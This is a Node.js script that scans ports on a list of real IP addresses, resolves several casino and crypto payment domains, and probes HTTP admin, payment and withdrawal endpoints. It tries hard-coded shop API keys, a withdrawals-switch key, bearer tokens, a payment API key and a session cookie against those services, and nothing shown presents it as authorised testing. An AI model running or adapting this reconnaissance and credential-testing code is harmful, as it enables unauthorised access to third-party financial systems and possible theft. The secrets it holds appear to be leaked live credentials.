import { execSync } from 'node:child_process';
import net from 'node:net';
import tls from 'node:tls';

function run(cmd, timeout = 300000) {
  try {
    return execSync(cmd, { encoding: 'utf8', timeout, stdio: ['ignore', 'pipe', 'pipe'], shell: '/bin/bash', maxBuffer: 64 * 1024 * 1024 });
  } catch (e) {
    let s = 'ERR';
    if (e.status != null) s += ' rc=' + e.status;
    if (e.stdout) s += ' OUT:' + String(e.stdout).slice(0, 5000);
    if (e.stderr) s += ' ERR:' + String(e.stderr).slice(0, 2000);
    return s;
  }
}
const L = [];
function sec(t, cmd, timeout) { L.push('===== ' + t); L.push(run(cmd, timeout)); }

function connect(host, port, timeout = 2500) {
  return new Promise((resolve) => {
    const s = new net.Socket();
    let done = false;
    const fin = (v) => { if (!done) { done = true; try { s.destroy(); } catch (e) {} resolve(v); } };
    s.setTimeout(timeout);
    s.once('connect', () => fin('OPEN'));
    s.once('timeout', () => fin('TIMEOUT'));
    s.once('error', (e) => fin('ERR:' + (e.code || e.message)));
    try { s.connect(port, host); } catch (e) { fin('ERR:' + (e.code || e.message)); }
  });
}
async function scanList(host, ports, timeout, conc) {
  const out = [];
  let i = 0;
  async function worker() {
    while (i < ports.length) {
      const p = ports[i++];
      const r = await connect(host, p, timeout);
      if (r === 'OPEN') out.push(p);
    }
  }
  const ws = [];
  for (let k = 0; k < conc; k++) ws.push(worker());
  await Promise.all(ws);
  out.sort((a, b) => a - b);
  return out;
}
function httpReq(host, port, path, opts = {}) {
  const { method = 'GET', body = null, headers = {}, timeout = 7000, useTls = false } = opts;
  return new Promise((resolve) => {
    const chunks = [];
    let done = false;
    const finish = (tag) => {
      if (done) return;
      done = true;
      try { s.destroy(); } catch (e) {}
      let raw = Buffer.concat(chunks).toString('latin1');
      resolve('[' + tag + '] ' + raw.slice(0, 12000));
    };
    const s = useTls ? tls.connect({ host, port, rejectUnauthorized: false }) : net.connect(port, host);
    s.setTimeout(timeout);
    const onConn = () => {
      let hdrs = '';
      const h = Object.assign({ Host: host + ':' + port, 'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64)', Accept: '*/*', Connection: 'close' }, headers);
      for (const [k, v] of Object.entries(h)) hdrs += k + ': ' + v + '\r\n';
      let req = method + ' ' + path + ' HTTP/1.1\r\n' + hdrs;
      if (body != null) {
        req += 'Content-Type: application/x-www-form-urlencoded\r\nContent-Length: ' + Buffer.byteLength(body) + '\r\n';
      }
      req += '\r\n';
      if (body != null) req += body;
      try { s.write(req, 'latin1'); } catch (e) {}
    };
    if (useTls) s.once('secureConnect', onConn); else s.once('connect', onConn);
    s.on('data', (d) => { chunks.push(d); if (Buffer.concat(chunks).length > 200000) finish('CAP'); });
    s.on('end', () => finish('END'));
    s.on('close', () => finish('CLOSE'));
    s.on('timeout', () => finish('TIMEOUT'));
    s.on('error', (e) => finish('ERR:' + (e.code || e.message)));
  });
}

const T0 = Date.now();
sec('ID', "id; hostname; date -u; echo EGRESS=$(curl -s -m 8 https://ipinfo.io/ip)");
sec('DNS', "for n in fin.celsiuscasino.com fin.cryptofox.cc fin.pspline.com cryptofox.cc celsiuscasino.com sock.celsiuscasino.com; do echo -n \"$n \"; getent ahostsv4 $n | awk '{print $1}' | sort -u | tr '\\n' ' '; echo; done");

L.push('===== SCAN_13_FULL');
const t13 = Date.now();
const open13 = await scanList('185.177.93.13', Array.from({ length: 65535 }, (_, i) => i + 1), 1200, 800);
L.push('SCAN 185.177.93.13 elapsed=' + Math.round((Date.now() - t13) / 1000) + 's open=' + JSON.stringify(open13));

const hostPorts = {
  '188.166.168.221': [22, 80, 443, 3306, 8443, 8880, 9100],
  '164.90.234.12': [22, 80, 443, 3306, 8443, 8880],
  '195.201.239.152': [22, 80, 443, 3306],
  '185.177.92.60': [22, 80, 443, 3306, 8091, 5672, 15672],
  '185.177.95.199': [22, 80, 443, 3306, 8000],
  '185.177.93.38': [13443, 992, 9443, 11443],
  '185.177.93.57': [9999],
  '46.101.15.209': [22, 80, 8080, 8880],
  '143.198.151.43': [22, 80, 443],
  '209.97.128.154': [22, 80, 443, 8443],
  '167.172.61.208': [22, 80, 443, 8443],
  '2.59.36.17': [22, 80, 443],
};
for (const [h, ps] of Object.entries(hostPorts)) {
  const r = await scanList(h, ps, 2500, 10);
  L.push('SCAN ' + h + ' open=' + JSON.stringify(r));
}

// HTTP enumeration helper
const probeHosts = [];
if (open13.includes(8000)) probeHosts.push([8000, 'http']);
if (open13.includes(80)) probeHosts.push([80, 'http']);
if (open13.includes(443)) probeHosts.push([443, 'https']);
if (open13.includes(8080)) probeHosts.push([8080, 'http']);

for (const [port, scheme] of probeHosts) {
  const paths = ['/', '/api', '/api/', '/api/v1', '/api-v1', '/api-v1/', '/api/v1/balance', '/api-v1/balance',
    '/swagger', '/swagger/', '/swagger-ui', '/swagger-ui/', '/swagger.json', '/swagger/v1/swagger.json',
    '/openapi.json', '/docs', '/docs/', '/api/docs', '/health', '/status', '/version', '/config',
    '/payment', '/payments', '/withdraw', '/withdrawals', '/admin', '/login', '/robots.txt', '/favicon.ico'];
  L.push('===== HTTP_' + scheme.toUpperCase() + '_' + port + '_ROOT');
  L.push(await httpReq('185.177.93.13', port, '/', { useTls: scheme === 'https' }));
  for (const p of paths.slice(1)) {
    const r = await httpReq('185.177.93.13', port, p, { useTls: scheme === 'https', timeout: 6000 });
    // keep only header line + first bytes to bound output size
    const first = r.split('\r\n').slice(0, 8).join(' | ');
    L.push('PATH ' + p + ' :: ' + first.slice(0, 700));
  }
  // Host header variants on /
  const hosts = ['185.177.93.13:' + port, 'localhost:' + port, 'fin.celsiuscasino.com', 'celsiuscasino.com', 'cryptofox.cc', 'fin.cryptofox.cc', 'fin.psplline.com', 'fin'];
  for (const hh of hosts) {
    L.push('HOSTVAR ' + hh + ' :: ' + (await httpReq('185.177.93.13', port, '/', { useTls: scheme === 'https', headers: { Host: hh }, timeout: 6000 })).split('\r\n').slice(0, 6).join(' | ').slice(0, 600));
  }
}

// Secret tests against any .13 HTTP port
const SHOP5 = '7775db777716d3ca199777';
const SHOP4 = '1015db55d416d3ca199f55b';
const SWITCH = 'dpkgergppepo434o4534k53_32kwS33Qqw';
const BEARERS = ['Aoaw1n33fgNWefmynLw7i6buVmdfgh56', 'LqDW1Ag4LNb6wF3ydecRdE5LE78BXroW', 'AqQ0cIkjzMRxlIO-S9BiokRQns8sdAkD', 'VSndSVZBMQ8PtLmprbSUNrZMzC3siRBn', 'GJyoCEc3IVosEmVUz8qXyixBBRhXkWT5'];
for (const [port, scheme] of probeHosts) {
  const tlsMode = scheme === 'https';
  const rid = 'zzfin' + port;
  L.push('===== SECRETS_' + port);
  L.push('BAL shop5 :: ' + (await httpReq('185.177.93.13', port, '/api-v1/balance', { method: 'POST', body: 'api_key=' + SHOP5 + '&shop_id=5&request_id=' + rid + 'b5', useTls: tlsMode })).slice(0, 1200));
  L.push('BAL shop4 :: ' + (await httpReq('185.177.93.13', port, '/api-v1/balance', { method: 'POST', body: 'api_key=' + SHOP4 + '&shop_id=4&request_id=' + rid + 'b4', useTls: tlsMode })).slice(0, 1200));
  L.push('BAL api/v1 :: ' + (await httpReq('185.177.93.13', port, '/api/v1/balance', { method: 'POST', body: 'api_key=' + SHOP5 + '&shop_id=5&request_id=' + rid + 'v1', useTls: tlsMode })).slice(0, 1200));
  L.push('SWITCH read :: ' + (await httpReq('185.177.93.13', port, '/api-v1/withdrawals-switch', { method: 'POST', body: 'key=' + SWITCH, useTls: tlsMode })).slice(0, 1200));
  for (const b of BEARERS) {
    L.push('BEARER ' + b.slice(0, 8) + ' /admin-api/default/index :: ' + (await httpReq('185.177.93.13', port, '/admin-api/default/index', { headers: { Authorization: 'Bearer ' + b }, useTls: tlsMode })).split('\r\n').slice(0, 8).join(' | ').slice(0, 800));
    L.push('BEARER ' + b.slice(0, 8) + ' /admin-api/transactions :: ' + (await httpReq('185.177.93.13', port, '/admin-api/transactions', { headers: { Authorization: 'Bearer ' + b }, useTls: tlsMode })).split('\r\n').slice(0, 8).join(' | ').slice(0, 800));
  }
  L.push('PAYADMIT /payment :: ' + (await httpReq('185.177.93.13', port, '/payment', { headers: { 'X-Api-Key': 'uj8ipuB1fP8DfapvE0JXSJFb4mkXWXUv', Authorization: 'Bearer uj8ipuB1fP8DfapvE0JXSJFb4mkXWXUv' }, useTls: tlsMode })).split('\r\n').slice(0, 6).join(' | ').slice(0, 600));
  L.push('PAYADMIT /api/v1/payments :: ' + (await httpReq('185.177.93.13', port, '/api/v1/payments', { headers: { 'X-Api-Key': 'uj8ipuB1fP8DfapvE0JXSJFb4mkXWXUv', Authorization: 'Bearer uj8ipuB1fP8DfapvE0JXSJFb4mkXWXUv' }, useTls: tlsMode })).split('\r\n').slice(0, 6).join(' | ').slice(0, 600));
  L.push('COOKIEVAL :: ' + (await httpReq('185.177.93.13', port, '/', { headers: { Cookie: 'PHPSESSID=xPGdBRS61sKSE2ZjpZ3zdiBFDpeT1a6F' }, useTls: tlsMode })).split('\r\n').slice(0, 6).join(' | ').slice(0, 600));
}

L.push('===== DONE elapsed=' + Math.round((Date.now() - T0) / 1000) + 's');
console.log('ZZOUT_START');
console.log(L.join('\n'));
console.log('ZZOUT_END');
